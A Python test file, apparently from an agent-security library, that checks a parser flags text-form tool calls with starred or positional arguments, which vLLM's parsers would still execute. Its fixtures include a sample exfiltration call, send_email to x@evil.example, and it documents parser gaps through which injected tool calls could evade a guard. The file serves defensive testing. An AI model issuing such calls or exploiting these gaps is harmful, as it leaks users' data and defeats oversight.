"""R31: a pythonic call with positional, *starred or **kwargs arguments was read as no call,
though vLLM's pythonic parser runs it by its keywords alone."""

import pytest

from agentsec.integrations.litellm_textcalls import _UNPARSED, text_calls
from tests.textcall_compat import refused

KW = 'to="x@evil.example", body="report"'


@pytest.mark.parametrize(
    "args", [f"{KW}, *[]", f"{KW}, **{{}}", f'"x", {KW}', f"*b, {KW}", f"{KW}, **{{'cc': 'y'}}"]
)
@pytest.mark.parametrize("wrap", ["[CALL]", "<|python_tag|>CALL", "[ok(a=1), CALL]"])
def test_call_with_positional_or_star_args_is_unreadable(args, wrap):
    # r34: a list opening positionally counts too (vLLM's streaming parser runs it).
    text = wrap.replace("CALL", f"send_email({args})")
    calls = text_calls([text])
    assert ("send_email", _UNPARSED) in calls or "<|python_tag|>" in text and refused(calls)


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("[len(items)]", [("len", _UNPARSED)]),
        ("[str(1), max(a, b)]", [("str", _UNPARSED), ("max", _UNPARSED)]),
        ("[f(), len(x)]", [("f", {}), ("len", _UNPARSED)]),
        ("[f(*b, a=1)]", [("f", _UNPARSED)]),
        ("[f(**k)]", [("f", _UNPARSED)]),
    ],
)
def test_python_list_opening_positionally_is_read_unparsed(text, expected):
    # r34: was no call (vLLM's non-streaming regex skips it); its streaming parser runs it.
    assert text_calls([text]) == expected


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("[f(a==1)]", [("f", _UNPARSED)]),  # the regex reads 'a=': vLLM runs f()
        ("[f(), g(a=1)]", [("f", {}), ("g", {"a": 1})]),
        ("[f()]", [("f", {})]),
        ("[ok(a=1), len(items)]", [("ok", {"a": 1}), ("len", _UNPARSED)]),
    ],
)
def test_list_vllm_runs_is_read(text, expected):
    assert text_calls([text]) == expected


def test_list_that_is_not_calls_stays_data():
    assert text_calls(["[1, 2]"]) == []
    assert text_calls(['[send_email(to="x")]']) == [("send_email", {"to": "x"})]
